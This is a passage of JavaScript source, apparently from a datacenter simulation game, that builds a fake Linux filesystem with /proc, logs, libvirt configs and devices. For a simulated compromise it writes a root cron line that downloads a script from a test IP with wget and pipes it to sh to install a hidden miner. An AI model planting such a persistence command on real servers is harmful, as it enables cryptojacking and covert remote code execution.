    const SEC = DCT.sim.security.ensure(state);
    const out = ['', 'Start-Date: 2024-08-27  14:02:11', 'Commandline: /usr/bin/unattended-upgrade', 'Upgrade: libssl3t64:amd64 (3.0.13-0ubuntu3.1, 3.0.13-0ubuntu3.4)', 'End-Date: 2024-08-27  14:02:19', ''];
    for (const a of SEC.advisories) {
      if (!a.patched.includes(dev.id)) continue;
      const pkg = DCT.data.security.advisories[a.kind].pkg;
      const c = T.clock(a.at || state.time.hour, 300);
      out.push('Start-Date: ' + c.Y + '-' + z2(c.M) + '-' + z2(c.D) + '  ' + z2(c.hh) + ':' + z2(c.mm) + ':' + z2(c.ss), 'Commandline: apt upgrade', 'Upgrade: ' + pkg + ':amd64', 'End-Date: ' + c.Y + '-' + z2(c.M) + '-' + z2(c.D) + '  ' + z2(c.hh) + ':' + z2(c.mm + 1 > 59 ? 59 : c.mm + 1) + ':' + z2(c.ss), '');
    }
    return out;
  }
  function cpuinfo(dev) {
    const c = dev.config;
    const cpu = HW.cpus[c.cpu];
    const amd = cpu.name.startsWith('AMD');
    const sp = DCT.sim.hw.specs(dev);
    const tpc = cpu.threads / cpu.cores;
    const flags = amd
      ? 'fpu vme de pse tsc msr pae mce cx8 apic sep mtrr pge mca cmov pat pse36 clflush mmx fxsr sse sse2 ht syscall nx mmxext fxsr_opt pdpe1gb rdtscp lm constant_tsc rep_good amd_lbr_v2 nopl nonstop_tsc cpuid extd_apicid aperfmperf rapl pni pclmulqdq monitor ssse3 fma cx16 pcid sse4_1 sse4_2 x2apic movbe popcnt aes xsave avx f16c rdrand lahf_lm cmp_legacy svm extapic cr8_legacy abm sse4a misalignsse 3dnowprefetch osvw ibs skinit wdt tce topoext perfctr_core perfctr_nb bpext perfctr_llc mwaitx cpb cat_l3 cdp_l3 hw_pstate ssbd mba perfmon_v2 ibrs ibpb stibp ibrs_enhanced vmmcall fsgsbase bmi1 avx2 smep bmi2 erms invpcid cqm rdt_a avx512f avx512dq rdseed adx smap avx512ifma clflushopt clwb avx512cd sha_ni avx512bw avx512vl xsaveopt xsavec xgetbv1 xsaves cqm_llc cqm_occup_llc cqm_mbm_total cqm_mbm_local avx512_bf16 clzero irperf xsaveerptr rdpru wbnoinvd amd_ppin cppc arat npt lbrv svm_lock nrip_save tsc_scale vmcb_clean flushbyasid decodeassists pausefilter pfthreshold avic v_vmsave_vmload vgif x2avic v_spec_ctrl vnmi avx512vbmi umip pku ospke avx512_vbmi2 gfni vaes vpclmulqdq avx512_vnni avx512_bitalg avx512_vpopcntdq la57 rdpid overflow_recov succor smca fsrm flush_l1d'
      : 'fpu vme de pse tsc msr pae mce cx8 apic sep mtrr pge mca cmov pat pse36 clflush dts acpi mmx fxsr sse sse2 ss ht tm pbe syscall nx pdpe1gb rdtscp lm constant_tsc art arch_perfmon pebs bts rep_good nopl xtopology nonstop_tsc cpuid aperfmperf tsc_known_freq pni pclmulqdq dtes64 monitor ds_cpl vmx smx est tm2 ssse3 sdbg fma cx16 xtpr pdcm pcid dca sse4_1 sse4_2 x2apic movbe popcnt tsc_deadline_timer aes xsave avx f16c rdrand lahf_lm abm 3dnowprefetch cpuid_fault epb cat_l3 cat_l2 cdp_l3 intel_ppin cdp_l2 ssbd mba ibrs ibpb stibp ibrs_enhanced tpr_shadow flexpriority ept vpid ept_ad fsgsbase tsc_adjust bmi1 avx2 smep bmi2 erms invpcid cqm rdt_a avx512f avx512dq rdseed adx smap avx512ifma clflushopt clwb intel_pt avx512cd sha_ni avx512bw avx512vl xsaveopt xsavec xgetbv1 xsaves cqm_llc cqm_occup_llc cqm_mbm_total cqm_mbm_local split_lock_detect user_shstk avx_vnni avx512_bf16 wbnoinvd dtherm ida arat pln pts hfi vnmi avx512vbmi umip pku ospke waitpkg avx512_vbmi2 gfni vaes vpclmulqdq avx512_vnni avx512_bitalg tme avx512_vpopcntdq la57 rdpid bus_lock_detect cldemote movdiri movdir64b enqcmd fsrm md_clear serialize tsxldtrk pconfig arch_lbr ibt amx_bf16 avx512_fp16 amx_tile amx_int8 flush_l1d arch_capabilities';
    const out = [];
    for (let i = 0; i < sp.vcpu; i++) {
      const sock = Math.floor((i % (cpu.cores * c.cpuCount)) / cpu.cores);
      const core = i % cpu.cores;
      out.push('processor\t: ' + i, 'vendor_id\t: ' + (amd ? 'AuthenticAMD' : 'GenuineIntel'), 'cpu family\t: ' + (amd ? 25 : 6), 'model\t\t: ' + (amd ? 17 : 143), 'model name\t: ' + LX().cpuName(cpu), 'stepping\t: ' + (amd ? 1 : 8), 'microcode\t: ' + (amd ? '0xa101148' : '0x2b000590'), 'cpu MHz\t\t: ' + (cpu.ghz * 1000 + (hash('mhz' + i) % 300)).toFixed(3), 'cache size\t: ' + (amd ? '1024 KB' : '30720 KB'), 'physical id\t: ' + sock, 'siblings\t: ' + cpu.threads, 'core id\t\t: ' + core, 'cpu cores\t: ' + cpu.cores, 'apicid\t\t: ' + (sock * 128 + core * tpc + (i >= cpu.cores * c.cpuCount ? 1 : 0)), 'initial apicid\t: ' + (sock * 128 + core * tpc), 'fpu\t\t: yes', 'fpu_exception\t: yes', 'cpuid level\t: ' + (amd ? 16 : 32), 'wp\t\t: yes', 'flags\t\t: ' + flags, 'bugs\t\t: ' + (amd ? 'sysret_ss_attrs spectre_v1 spectre_v2 spec_store_bypass srso' : 'spectre_v1 spectre_v2 spec_store_bypass swapgs eibrs_pbrsb bhi'), 'bogomips\t: ' + (cpu.ghz * 2000).toFixed(2), 'clflush size\t: 64', 'cache_alignment\t: 64', 'address sizes\t: ' + (amd ? '52 bits physical, 57 bits virtual' : '46 bits physical, 57 bits virtual'), 'power management:', '');
    }
    return out;
  }
  function meminfo(env) {
    const mu = LX().memUse(env);
    const kb = (gb) => lpad(Math.round(gb * 1048576), 8) + ' kB';
    const totalKB = mu.total;
    return ['MemTotal:       ' + kb(totalKB), 'MemFree:        ' + kb(mu.free), 'MemAvailable:   ' + kb(mu.avail), 'Buffers:        ' + kb(0.3), 'Cached:         ' + kb(mu.cache - 0.3), 'SwapCached:     ' + kb(0), 'Active:         ' + kb(mu.used * 0.7), 'Inactive:       ' + kb(mu.cache * 0.6), 'Active(anon):   ' + kb(mu.used * 0.65), 'Inactive(anon): ' + kb(0.01), 'Active(file):   ' + kb(mu.cache * 0.3), 'Inactive(file): ' + kb(mu.cache * 0.6), 'Unevictable:    ' + kb(0.03), 'Mlocked:        ' + kb(0.03), 'SwapTotal:      ' + kb(8), 'SwapFree:       ' + kb(8), 'Zswap:          ' + kb(0), 'Zswapped:       ' + kb(0), 'Dirty:          ' + kb(0.0004), 'Writeback:      ' + kb(0), 'AnonPages:      ' + kb(mu.used * 0.66), 'Mapped:         ' + kb(0.4), 'Shmem:          ' + kb(0.005), 'KReclaimable:   ' + kb(0.6), 'Slab:           ' + kb(1.4), 'SReclaimable:   ' + kb(0.6), 'SUnreclaim:     ' + kb(0.8), 'KernelStack:    ' + kb(0.03), 'PageTables:     ' + kb(0.09), 'CommitLimit:    ' + kb(totalKB / 2 + 8), 'Committed_AS:   ' + kb(mu.used * 1.1), 'VmallocTotal:   34359738367 kB', 'VmallocUsed:    ' + kb(0.5), 'Percpu:         ' + kb(0.1), 'HardwareCorrupted:     0 kB', 'AnonHugePages:  ' + kb(mu.used * 0.5), 'HugePages_Total:       0', 'HugePages_Free:        0', 'HugePages_Rsvd:        0', 'HugePages_Surp:        0', 'Hugepagesize:       2048 kB', 'Hugetlb:               0 kB', 'DirectMap4k:    ' + kb(0.9), 'DirectMap2M:    ' + kb(30), 'DirectMap1G:    ' + kb(Math.max(0, totalKB - 31))];
  }

  // ---------------- Pacotes instalados ----------------
  /** Pacotes extras (apt/dnf install) instalados neste host. */
  function extraPkgs(dev) { return (dev.pkgs || []).slice(); }

  // ---------------- Árvore ----------------
  function tree(env) {
    const { state, dev } = env;
    const id = distroId(dev);
    const C = LX().useDistro(dev);
    const host = T.hostName(dev);
    const rhel = id === 'rhel';
    const boot = dev.bootAt != null ? dev.bootAt : state.time.hour;
    const now = state.time.hour;
    const P = pkgDate(id);
    const ro = { ro: true, size: 0, mtime: boot };
    const sys = (o) => Object.assign({ mtime: P }, o);
    const cfg = (body, o) => F(body, sys(o));
    const exe = (o) => F(['\u007fELF\u0002\u0001\u0001'], sys(Object.assign({ mode: 'rwxr-xr-x', bin: true, size: 30000 + hash(JSON.stringify(o || {})) % 900000 }, o)));
    const u = LX().diskUsage(state, dev);
    const Lo = LX().layout(dev);
    const qUser = rhel ? 'qemu' : 'libvirt-qemu';
    const vmList = vms().ofHost(state, dev.id);
    const mn = state.incidents.find((x) => x.kind === 'host_compromise' && x.targetId === dev.id && x.status === 'open');
    const pend = DCT.sim.security.ensure(state).advisories.filter((a) => a.pending.includes(dev.id));
    const SEC = DCT.sim.security;

    // /usr/bin e /usr/sbin: os comandos que o shell conhece (e mais alguns comuns)
    const BIN = ['awk', 'base64', 'basename', 'bash', 'cat', 'chmod', 'chown', 'clear', 'cp', 'curl', 'cut', 'date', 'dd', 'df', 'diff', 'dirname', 'dmesg', 'du', 'echo', 'env', 'false', 'find', 'free', 'grep', 'groups', 'gzip', 'head', 'hostname', 'hostnamectl', 'id', 'ip', 'journalctl', 'kill', 'last', 'less', 'ln', 'ls', 'lsblk', 'lscpu', 'lsmod', 'lspci', 'man', 'md5sum', 'mkdir', 'more', 'mount', 'mv', 'nano', 'nl', 'nproc', 'pgrep', 'pidof', 'ping', 'pkill', 'printenv', 'printf', 'ps', 'pwd', 'readlink', 'realpath', 'rev', 'rm', 'rmdir', 'scp', 'sed', 'sha256sum', 'sleep', 'sort', 'ss', 'ssh', 'stat', 'sudo', 'systemctl', 'tac', 'tail', 'tar', 'tee', 'timedatectl', 'top', 'touch', 'tr', 'true', 'uname', 'uniq', 'uptime', 'vi', 'virsh', 'vmstat', 'w', 'watch', 'wc', 'which', 'who', 'whoami', 'xargs', 'yes', 'column', 'file', 'tracepath', 'traceroute', 'mtr', 'ipmitool', 'smartctl', 'qemu-img']
      .concat(id === 'ubuntu' ? ['htop', 'lsb_release', 'snap', 'apt', 'apt-get', 'dpkg', 'wget', 'vim', 'resolvectl', 'netplan', 'landscape-sysinfo'] : id === 'debian' ? ['apt', 'apt-get', 'dpkg', 'wget', 'nano'] : ['dnf', 'yum', 'rpm', 'subscription-manager', 'firewall-cmd', 'nmcli', 'needs-restarting', 'getenforce', 'sestatus'])
      .concat(id === 'rhel' ? [] : ['crontab'], id === 'rhel' ? ['crontab'] : [])
      .concat(extraPkgs(dev).flatMap((p) => (T.bash && T.bash.PKG[p] ? T.bash.PKG[p].bins : [])));
    if (dev.config && dev.config.gpu && dev.config.gpu !== 'mi300x') BIN.push('nvidia-smi');
    if (dev.config && dev.config.gpu === 'mi300x') BIN.push('rocm-smi', 'amd-smi');
    const SBIN = ['reboot', 'shutdown', 'poweroff', 'halt', 'fdisk', 'blkid', 'lvs', 'vgs', 'pvs', 'lvdisplay', 'mkfs.ext4', 'fsck', 'ethtool', 'sshd', 'libvirtd', 'virtlogd', 'agetty', 'modprobe', 'sysctl', 'ss', 'iptables', 'nft', 'dmidecode', 'rasdaemon', 'irqbalance', 'useradd', 'usermod', 'chpasswd', 'visudo', 'parted', 'swapon', 'lsof'].concat(rhel ? ['NetworkManager', 'firewalld', 'chronyd', 'crond', 'auditd', 'tuned'] : ['cron', 'rsyslogd']);
    const binDir = () => { const o = {}; for (const b of BIN) o[b] = exe({ size: 20000 + hash('b' + b) % 300000 }); o['[' ] = exe(); return o; };
    const sbinDir = () => { const o = {}; for (const b of SBIN) o[b] = exe({ size: 20000 + hash('s' + b) % 300000 }); if (!rhel) { o.reboot = L('/bin/systemctl'); o.shutdown = L('/bin/systemctl'); o.poweroff = L('/bin/systemctl'); o.halt = L('/bin/systemctl'); } return o; };

    // /var/log
    const journalDir = () => {
      const mid = hex('mid' + dev.id, 32);
      const n = Math.max(2, Math.min(9, Math.round(u.journal * 2)));
      const files = {};
      const total = u.journal * GB;
      const each = Math.floor((total * 0.9) / n);
      for (let i = 0; i < n; i++) files['system@' + hex('j' + i + dev.id, 32) + '-' + hex('k' + i, 16) + '-' + hex('t' + i + dev.id, 16) + '.journal'] = F(['LPKSHHRH'], { bin: true, size: each, owner: 'root', group: 'systemd-journal', mode: 'rw-r-----+', mtime: Math.max(0, now - (n - i) * 18), onRemove: freeDisk });
      files['system.journal'] = F(['LPKSHHRH'], { bin: true, size: Math.floor(total * 0.1), owner: 'root', group: 'systemd-journal', mode: 'rw-r-----+', mtime: now, onRemove: freeDisk });
      files['user-1000.journal'] = F(['LPKSHHRH'], { bin: true, size: 8388608, owner: 'root', group: 'systemd-journal', mode: 'rw-r-----+', mtime: now - 40 });
      return { [mid]: D(files, { owner: 'root', group: 'systemd-journal', mode: 'rwxr-sr-x+', mtime: now }) };
    };
    function freeDisk() { DCT.sim.incidents.freeDisk(state, dev.id); dev._vacuumed = state.time.hour; }
    const libvirtLog = () => { const o = {}; for (const c of vmList) o[vms().name(state, c) + '.log'] = F(() => qemuLog(env, c), { owner: 'root', group: 'root', mode: 'rw-------', mtime: c.startedAt || boot }); return o; };
    const logDir = () => {
      const o = {
        journal: D(journalDir, { owner: 'root', group: 'systemd-journal', mode: 'rwxr-sr-x+', mtime: now, du: u.journal * GB }),
        libvirt: D({ qemu: D(libvirtLog, { mode: 'rwx------', mtime: now }), 'libvirtd.log': F([]) }, { mode: 'rwx------', mtime: boot }),
        btmp: F([], { bin: true, size: 0, group: 'utmp', mode: 'rw-rw----', mtime: boot }),
        wtmp: F(['\u0002'], { bin: true, size: 38016, group: 'utmp', mode: 'rw-rw-r--', mtime: now }),
        lastlog: F(['\u0000'], { bin: true, size: 292292, group: 'utmp', mode: 'rw-rw-r--', mtime: now }),
      };
      if (rhel) {
        Object.assign(o, {
          messages: F(() => syslogFile(env, {}), { mode: 'rw-------', mtime: now }),
          secure: F(() => authLog(env, bsd), { mode: 'rw-------', mtime: now }),
          cron: F(() => Array.from({ length: 12 }, (_, i) => bsd(T.clock(Math.max(0, now - 11 + i), 1)) + ' ' + host + ' CROND[' + (30000 + hash('c' + i) % 9000) + ']: (root) CMD (run-parts /etc/cron.hourly)'), { mode: 'rw-------', mtime: now }),
          'dnf.log': F(['2024-04-18T11:31:02-0300 INFO --- logging initialized ---', '2024-04-18T11:31:02-0300 DDEBUG timer: config: 3 ms', '2024-04-18T11:31:05-0300 DEBUG Updating Subscription Management repositories.'], { mtime: now - 3 }),
          audit: D({ 'audit.log': F(() => ['type=DAEMON_START msg=audit(' + (1798772400 + boot * 3600) + '.031:6412): op=start ver=3.1.2 format=enriched kernel=' + C.kernel + ' auid=4294967295 pid=781 uid=0 ses=4294967295 subj=system_u:system_r:auditd_t:s0 res=success', 'type=USER_LOGIN msg=audit(' + (1798772400 + now * 3600) + '.402:9182): pid=' + sessionPid(state, dev) + ' uid=0 auid=0 ses=12 subj=system_u:system_r:sshd_t:s0-s0:c0.c1023 msg=\'op=login id=0 exe="/usr/sbin/sshd" hostname=? addr=' + T.NOC.ip + ' terminal=ssh res=success\''], { mode: 'rw-------', mtime: now }) }, { mode: 'rwx------' }),
          tuned: D({ 'tuned.log': F(['2024-04-18 11:33:10,441 INFO     tuned.daemon.daemon: starting tuning', "2024-04-18 11:33:10,442 INFO     tuned.profiles.loader: loading profile: virtual-host"]) }),
          anaconda: D({ 'anaconda.log': F(['11:20:04,190 INF anaconda: main: /sbin/anaconda --kickstart /run/install/ks.cfg']), 'ks-script-1.log': F([]) }, { mtime: [2024, 4, 18, 11, 25] }),
        });
      } else {
        Object.assign(o, {
          'auth.log': F(() => authLog(env, id === 'ubuntu' ? rfc3339 : bsd), { owner: id === 'ubuntu' ? 'syslog' : 'root', group: 'adm', mode: 'rw-r-----', mtime: now }),
          'dpkg.log': F(['2024-08-27 14:02:11 startup archives unpack', '2024-08-27 14:02:12 upgrade libssl3t64:amd64 3.0.13-0ubuntu3.1 3.0.13-0ubuntu3.4', '2024-08-27 14:02:12 status half-configured libssl3t64:amd64 3.0.13-0ubuntu3.4', '2024-08-27 14:02:12 status installed libssl3t64:amd64 3.0.13-0ubuntu3.4'], { mtime: now - 20 }),
          'alternatives.log': F(['update-alternatives 2024-08-27 13:58:02: run with --install /usr/bin/editor editor /usr/bin/vim.basic 30'], { mtime: P }),
          apt: D({ 'history.log': F(() => aptHistory(env), { mtime: now - 2 }), 'term.log': F(['', 'Log started: 2024-08-27  14:02:11', '(Reading database ... 112847 files and directories currently installed.)', 'Log ended: 2024-08-27  14:02:19'], { group: 'adm', mode: 'rw-r-----', mtime: now - 2 }), 'eipp.log.xz': F(['\u00fd7zXZ'], { bin: true, size: 21924 }) }, { mtime: now - 2 }),
          installer: D({ 'syslog': F(['(instalação)']), 'partman': F(['(instalação)']) }, { mtime: P }),
          private: D({}, { mode: 'rwx------', mtime: P }),
          faillog: F(['\u0000'], { bin: true, size: 32064, group: 'utmp', mode: 'rw-rw-r--', mtime: P }),
        });
        if (id === 'ubuntu') {
          Object.assign(o, {
            syslog: F(() => syslogFile(env, {}), { owner: 'syslog', group: 'adm', mode: 'rw-r-----', mtime: now }),
            'kern.log': F(() => syslogFile(env, { kernel: true }), { owner: 'syslog', group: 'adm', mode: 'rw-r-----', mtime: now }),
            'cloud-init.log': F(['2024-08-27 16:58:42,113 - util.py[DEBUG]: Cloud-init v. 24.2-0ubuntu1~24.04.2 running \'init-local\''], { owner: 'syslog', group: 'adm', mode: 'rw-r-----', mtime: P }),
            dmesg: F(() => LX().dmesgLines(state, dev).map((l) => (typeof l === 'string' ? l : l.t)), { group: 'adm', mode: 'rw-r-----', mtime: boot }),
            landscape: D({ 'sysinfo.log': F([]) }, { owner: 'landscape', group: 'landscape', mtime: P }),
            'unattended-upgrades': D({ 'unattended-upgrades.log': F(['2027-01-01 06:24:11,522 INFO Starting unattended upgrades script', '2027-01-01 06:24:11,523 INFO Allowed origins are: o=Ubuntu,a=noble, o=Ubuntu,a=noble-security, o=UbuntuESMApps,a=noble-apps-security', '2027-01-01 06:24:14,190 INFO No packages found that can be upgraded unattended and no pending auto-removals']) }, { owner: 'root', group: 'adm', mtime: now - 10 }),
          });
        } else {
          o.README = L('../../usr/share/doc/systemd/README.logs', { mtime: P });
        }
      }
      return o;
    };

    // /var/lib/libvirt
    const imagesDir = () => {
      const o = {};
      for (const c of vmList) o[vms().name(state, c) + '.qcow2'] = F(['QFI\u00fb'], { bin: true, owner: qUser, group: qUser === 'qemu' ? 'qemu' : 'kvm', mode: 'rw-------', size: Math.round(c.req.storageGB * 0.62 * GB), mtime: now, protect: 'disco da VM de um cliente em uso (/var/lib/libvirt/images)' });
      return o;
    };

    // /etc/libvirt/qemu
    const qemuEtc = () => {
      const o = { networks: D({ autostart: D({}), 'default.xml': cfg(['<network>', '  <name>default</name>', '  <uuid>' + LX().uuid('netdef' + dev.id) + '</uuid>', "  <forward mode='nat'/>", "  <bridge name='virbr0' stp='on' delay='0'/>", "  <ip address='192.168.122.1' netmask='255.255.255.0'>", '    <dhcp>', "      <range start='192.168.122.2' end='192.168.122.254'/>", '    </dhcp>', '  </ip>', '</network>'], { mode: 'rw-------' }) }, { mode: 'rwx------' }), autostart: D(() => { const a = {}; for (const c of vmList) a[vms().name(state, c) + '.xml'] = L('/etc/libvirt/qemu/' + vms().name(state, c) + '.xml'); return a; }) };
      for (const c of vmList) o[vms().name(state, c) + '.xml'] = F(() => domainXml(env, c), { mode: 'rw-------', mtime: c.startedAt || now });
      return o;
    };

    // cron do root: o invasor deixa uma linha que baixa o minerador
    const cronBody = () => (mn && !mn.cron ? ['* * * * * wget -q -O - http://198.51.100.77/ldr.sh | sh > /dev/null 2>&1'] : null);
    const removeCron = () => { if (mn && !mn.cron) SEC.removeCron(state, dev.id); };
    const cronFile = (o) => F(() => cronBody() || ['# DO NOT EDIT THIS FILE - edit the master and reinstall.'], Object.assign({ mode: 'rw-------', group: rhel ? 'root' : 'crontab', mtime: mn ? mn.openedAt : P, onRemove: removeCron, onWrite: (body) => { if (!body.some((l) => /ldr\.sh/.test(l))) removeCron(); } }, o));
    const spoolCron = () => (rhel ? (cronBody() ? { root: cronFile() } : {}) : { crontabs: D(() => (cronBody() ? { root: cronFile() } : {}), { group: 'crontab', mode: 'rwx-wx--T', mtime: mn ? mn.openedAt : P }) });

    // /proc
    const procDir = () => {
      const o = {};
      const mu = LX().memUse(env);
      const ld = LX().load(env);
      const ps = procs(env);
      for (const p of ps) {
        o[String(p.pid)] = D({
          cmdline: F([p.cmd.replace(/ /g, '\u0000')], { size: 0, ro: true }),
          comm: F([p.comm], { size: 0, ro: true }),
          status: F(['Name:\t' + p.comm, 'Umask:\t0022', 'State:\t' + (p.stat[0] === 'R' ? 'R (running)' : p.stat[0] === 'I' ? 'I (idle)' : 'S (sleeping)'), 'Tgid:\t' + p.pid, 'Pid:\t' + p.pid, 'PPid:\t' + p.ppid, 'Uid:\t0\t0\t0\t0', 'Gid:\t0\t0\t0\t0', 'VmPeak:\t' + lpad(p.vsz, 8) + ' kB', 'VmSize:\t' + lpad(p.vsz, 8) + ' kB', 'VmRSS:\t' + lpad(p.rss, 8) + ' kB', 'Threads:\t' + (p.vm ? p.vm.req.vcpu + 4 : 1)], { size: 0, ro: true }),
          exe: L(p.cmd.startsWith('[') ? '/nonexistent' : p.cmd.replace(/^-/, '/usr/bin/').split(' ')[0].replace(/^sshd:.*/, '/usr/sbin/sshd'), { ro: true }),
          cwd: L(p.self ? env.ctx.cwd || '/root' : p.miner ? '/tmp/.X11-unix' : '/', { ro: true }),
          environ: F([''], { size: 0, ro: true }),
        }, { mode: 'r-xr-xr-x', owner: p.user, group: p.user, ro: true, mtime: p.start, noRecurse: true });
      }
      Object.assign(o, {
        self: L(String(sessionPid(state, dev)), { ro: true }),
        cpuinfo: F(() => cpuinfo(dev), ro),
        meminfo: F(() => meminfo(env), ro),
        loadavg: F([ld.l1 + ' ' + ld.l5 + ' ' + ld.l15 + ' ' + (2 + Math.round(ld.l1)) + '/' + (ps.length + 400) + ' ' + (sessionPid(state, dev) + 3)], ro),
        uptime: F([((now - boot) * 3600 + env.now().mm * 60 + env.now().ss).toFixed(2) + ' ' + (((now - boot) * 3600 * DCT.sim.hw.specs(dev).vcpu) * (1 - ld.util)).toFixed(2)], ro),
        version: F(['Linux version ' + C.kernel + ' ' + C.builder + ' ' + C.build], ro),
        cmdline: F(['BOOT_IMAGE=/vmlinuz-' + C.kernel + ' root=' + C.root + ' ro console=tty0 console=ttyS1,115200n8' + (rhel ? ' crashkernel=1G-4G:192M,4G-64G:256M,64G-:512M resume=/dev/mapper/rhel-swap rd.lvm.lv=rhel/root rd.lvm.lv=rhel/swap' : '')], ro),
        mounts: F(() => mountLines(dev), ro),
        partitions: F(() => ['major minor  #blocks  name', ''].concat([['8', '0', DCT.sim.hw.specs(dev).storageGB, 'sda']].concat(Lo.parts.map((p, i) => ['8', String(i + 1), p.gb, p.name]), Lo.lvs.map((l) => ['252', String(l.dm), l.gb, 'dm-' + l.dm])).map((r) => lpad(r[0], 4) + lpad(r[1], 8) + lpad(Math.round(r[2] * 1048576), 11) + ' ' + r[3])), ro),
        swaps: F(['Filename\t\t\t\tType\t\tSize\t\tUsed\t\tPriority', (Lo.swapFile || Lo.swapDev.replace('/dev/mapper/rhel-swap', '/dev/dm-1')) + '\t\t\t\t' + (Lo.swapFile ? 'file' : 'partition') + '\t\t8388604\t\t0\t\t-2'], ro),
        mdstat: F(['Personalities : ', 'unused devices: <none>'], ro),
        modules: F(() => modules(dev).map((m) => m[0] + ' ' + m[1] + ' ' + m[2] + ' ' + (m[3] || '-') + ' Live 0x0000000000000000'), ro),
        filesystems: F(['nodev\tsysfs', 'nodev\ttmpfs', 'nodev\tproc', 'nodev\tcgroup2', 'nodev\tdevpts', '\text4', '\txfs', '\tvfat'], ro),
        net: D({ dev: F(() => netDev(env), ro), route: F(['Iface\tDestination\tGateway \tFlags\tRefCnt\tUse\tMetric\tMask\t\tMTU\tWindow\tIRTT', 'br0\t00000000\t0101000A\t0003\t0\t0\t0\t00000000\t0\t0\t0', 'br0\t0001000A\t00000000\t0001\t0\t0\t0\t00FFFFFF\t0\t0\t0'], ro) }, { ro: true }),
        sys: D({
          kernel: D({ hostname: F([host], { size: 0 }), osrelease: F([C.kernel], ro), ostype: F(['Linux'], ro), pid_max: F(['4194304'], ro), threads_max: F([String(Math.round(mu.total * 7800))], ro) }),
          vm: D({ swappiness: F([rhel ? '30' : '60'], { size: 0 }), overcommit_memory: F(['0'], { size: 0 }), 'nr_hugepages': F(['0'], { size: 0 }) }),
          net: D({ ipv4: D({ ip_forward: F(['1'], { size: 0 }), tcp_congestion_control: F(['cubic'], { size: 0 }) }) }),
        }, { mtime: boot }),
      });
      return o;
    };

    // /sys
    const sysDir = () => {
      const net = {};
      for (const i of LX().ifView(state, dev)) net[i.name] = D({ operstate: F([i.up ? 'up' : 'down'], ro), carrier: F([i.up ? '1' : '0'], ro), speed: F([i.up ? String(i.mbps) : '-1'], ro), mtu: F(['9000'], { size: 4096 }), address: F([i.mac], ro), duplex: F([i.up ? 'full' : 'unknown'], ro), master: L('../bond0', ro) }, { ro: true });
      net.lo = D({ operstate: F(['unknown'], ro), mtu: F(['65536'], { size: 4096 }), address: F(['00:00:00:00:00:00'], ro) }, { ro: true });
      net.bond0 = D({ operstate: F([LX().ifView(state, dev).some((i) => i.up) ? 'up' : 'down'], ro), bonding: D({ mode: F(['active-backup 1'], ro), slaves: F([LX().dataIfaces(dev).map((i) => i.name).join(' ')], ro), active_slave: F([(LX().ifView(state, dev).find((i) => i.up) || { name: '' }).name], ro) }, { ro: true }) }, { ro: true });
      net.br0 = D({ operstate: F([LX().ifView(state, dev).some((i) => i.up) ? 'up' : 'down'], ro), bridge: D({ stp_state: F(['0'], ro) }, { ro: true }) }, { ro: true });
      const m = EQ[dev.model];
      return {
        class: D({ net: D(net, { ro: true }), block: D({ sda: L('../../devices/pci0000:64/0000:64:02.0/0000:65:00.0/host0/target0:3:111/0:3:111:0/block/sda', ro) }, { ro: true }), dmi: D({ id: L('../../devices/virtual/dmi/id', ro) }, { ro: true }) }, { ro: true }),
        block: D({ sda: D({ size: F([String(Math.round(DCT.sim.hw.specs(dev).storageGB * 2097152))], ro), queue: D({ rotational: F([/hdd/.test(dev.config.drive) ? '1' : '0'], ro), scheduler: F(['[mq-deadline] none'], { size: 4096 }) }, { ro: true }), device: D({ model: F([LX().CONTROLLER[dev.model].split(' ').slice(0, 2).join(' ')], ro), vendor: F([m.vendor === 'Dell' ? 'DELL    ' : 'BROADCOM'], ro) }, { ro: true }) }, { ro: true }) }, { ro: true }),
        devices: D({ virtual: D({ dmi: D({ id: D({ sys_vendor: F([m.vendor === 'Dell' ? 'Dell Inc.' : m.vendor === 'HPE' ? 'HPE' : m.vendor === 'Lenovo' ? 'Lenovo' : 'Supermicro'], ro), product_name: F([m.name.replace(/^(Dell|HPE|Lenovo|Supermicro) /, '')], ro), product_serial: F([T.serial(dev)], Object.assign({ mode: 'r--------' }, ro)), bios_vendor: F([m.vendor === 'Dell' ? 'Dell Inc.' : 'American Megatrends International, LLC.'], ro), bios_version: F([m.vendor === 'Dell' ? '1.6.6' : '2.3.' + (hash(dev.model) % 9)], ro), board_vendor: F([m.vendor === 'Dell' ? 'Dell Inc.' : m.vendor], ro), chassis_type: F(['23'], ro) }, { ro: true }) }, { ro: true }) }, { ro: true }) }, { ro: true }),
        fs: D({ cgroup: D({}, { ro: true }) }, { ro: true }),
        kernel: D({ mm: D({ transparent_hugepage: D({ enabled: F(['[always] madvise never'], ro) }, { ro: true }) }, { ro: true }) }, { ro: true }),
        module: D({}, { ro: true }),
      };
    };

    // /dev
    const devDir = () => {
      const blk = (o) => F([], Object.assign({ dev: 'b', size: 0, group: 'disk', mode: 'rw-rw----', mtime: boot }, o));
      const chr = (o) => F([], Object.assign({ dev: 'c', size: 0, mode: 'rw-rw-rw-', mtime: boot }, o));
      const o = { sda: blk(), null: chr({ sink: true }), zero: chr(), random: chr(), urandom: chr(), tty: chr({ group: 'tty' }), console: chr({ mode: 'rw--w----', group: 'tty' }), kvm: chr({ group: 'kvm' }), ttyS1: chr({ group: 'dialout', mode: 'rw-rw----' }), pts: D({ 0: chr({ group: 'tty', mode: 'rw--w----' }), ptmx: chr() }, { mtime: boot }), shm: D({}, { mode: 'rwxrwxrwt', mtime: boot }), disk: D({ 'by-uuid': D(() => { const r = {}; for (const p of Lo.parts) r[p.uuid] = L('../../' + p.name); for (const l of Lo.lvs) r[l.uuid] = L('../../dm-' + l.dm); return r; }) }) };
      Lo.parts.forEach((p) => { o[p.name] = blk(); });
      if (Lo.lvs.length) {
        o.mapper = D(() => { const r = { control: chr({ mode: 'rw-------' }) }; for (const l of Lo.lvs) r[l.name] = L('../dm-' + l.dm); return r; });
        for (const l of Lo.lvs) o['dm-' + l.dm] = blk();
        o[Lo.lvs[0].vg] = D(() => { const r = {}; for (const l of Lo.lvs) r[l.lv] = L('../dm-' + l.dm); return r; });
      }
      if (dev.config && dev.config.gpu && dev.config.gpu !== 'mi300x') { for (let i = 0; i < dev.config.gpuCount; i++) o['nvidia' + i] = chr(); o.nvidiactl = chr(); }
      return o;
    };

    // /tmp: o minerador se esconde em /tmp/.X11-unix
    const tmpDir = () => {
